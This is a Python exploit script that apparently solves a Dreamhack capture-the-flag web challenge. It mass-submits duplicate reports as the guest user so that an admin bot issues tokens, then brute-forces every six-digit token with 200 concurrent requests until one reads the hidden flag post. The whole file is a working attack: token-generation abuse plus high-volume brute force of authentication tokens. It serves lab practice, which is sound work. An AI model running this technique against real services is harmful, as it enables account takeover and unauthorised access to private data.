import time
import asyncio
import aiohttp
import requests
from concurrent.futures import ThreadPoolExecutor

HOST = "http://host3.dreamhack.games:19378/"

N_REPORTS =  300     # leaked tokens
CONCURRENCY =  200   # in-flight guesses

BAIT_POST_ID = 1     # any existing, non-flag post works as the duplicate-report target
FLAG_POST_ID = 2      # the hidden post holding the flag

GUEST_USER = "guest"
GUEST_PASS = "guest"


# ---------- leak phase (sync, threaded -- this part is not the bottleneck,
# the admin bot's own pace is, but no reason to be slow on our side either) ----------

def leak_one(i):
    with requests.Session() as s:
        tok = s.post(f"{HOST}/api/auth", data={"username": GUEST_USER, "password": GUEST_PASS}).json()["data"]["token"]
        r = s.post(f"{HOST}/api/post/report", data={"token": tok, "post_id": BAIT_POST_ID, "reason": f"r{i}"}).json()
        return r.get("success", False)


def leak_tokens(n):
    print(f"[*] Submitting {n} duplicate reports on post_id={BAIT_POST_ID} (concurrently)...")
    with ThreadPoolExecutor(max_workers=32) as ex:
        results = list(ex.map(leak_one, range(n)))
    ok = sum(results)
    print(f"[*] {ok}/{n} reports submitted successfully.")
    print("[*] Admin bot will process these on its own ~0.1s-per-call pace; "
          "brute force starts immediately and runs while that happens.")


# ---------- brute force phase (async, one shared keep-alive connector) ----------

async def try_token(session, token, found_event, result_holder):
    if found_event.is_set():
        return
    try:
        async with session.post(f"{HOST}/api/post", data={"token": token, "post_id": FLAG_POST_ID}) as resp:
            j = await resp.json(content_type=None)
    except Exception:
        return
    if j.get("success"):
        result_holder["token"] = token
        result_holder["post"] = j["data"]["post"]
        found_event.set()


async def brute_force():
    found_event = asyncio.Event()
    result_holder = {}
    connector = aiohttp.TCPConnector(limit=CONCURRENCY, ttl_dns_cache=300)
    timeout = aiohttp.ClientTimeout(total=10)

    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
        sem = asyncio.Semaphore(CONCURRENCY)

        async def bounded(token):
            async with sem:
                await try_token(session, token, found_event, result_holder)

        scanned = 0
        batch_size = CONCURRENCY * 5
        v = 0
        while v < 1_000_000 and not found_event.is_set():
            batch = [f"{x:06d}" for x in range(v, min(v + batch_size, 1_000_000))]
            tasks = [asyncio.create_task(bounded(t)) for t in batch]
            await asyncio.gather(*tasks)
            scanned += len(batch)
            v += batch_size
            if scanned % (batch_size * 4) == 0:
                print(f"    ...scanned {scanned} tokens")
            if found_event.is_set():
                break

        return result_holder


async def main_async():
    start = time.time()
    result = await brute_force()
    elapsed = time.time() - start
    if result.get("token"):
        print(f"[+] Found admin token: {result['token']}  (after {elapsed:.1f}s)")
        print(f"[+] Flag post title : {result['post']['title']}")
        print(f"[+] Flag post author: {result['post']['author']}")
        print(f"[+] FLAG: {result['post']['content']}")
    else:
        print("[-] No admin token found. Increase N_REPORTS (arg 2) and re-run, "
              "or the bot may not have finished processing yet -- wait longer "
              "before scanning, or just re-run the brute force alone.")


def main():
    print(f"[*] Target: {HOST}  N_REPORTS={N_REPORTS}  CONCURRENCY={CONCURRENCY}")
    leak_tokens(N_REPORTS)
    asyncio.run(main_async())


if __name__ == "__main__":
    main()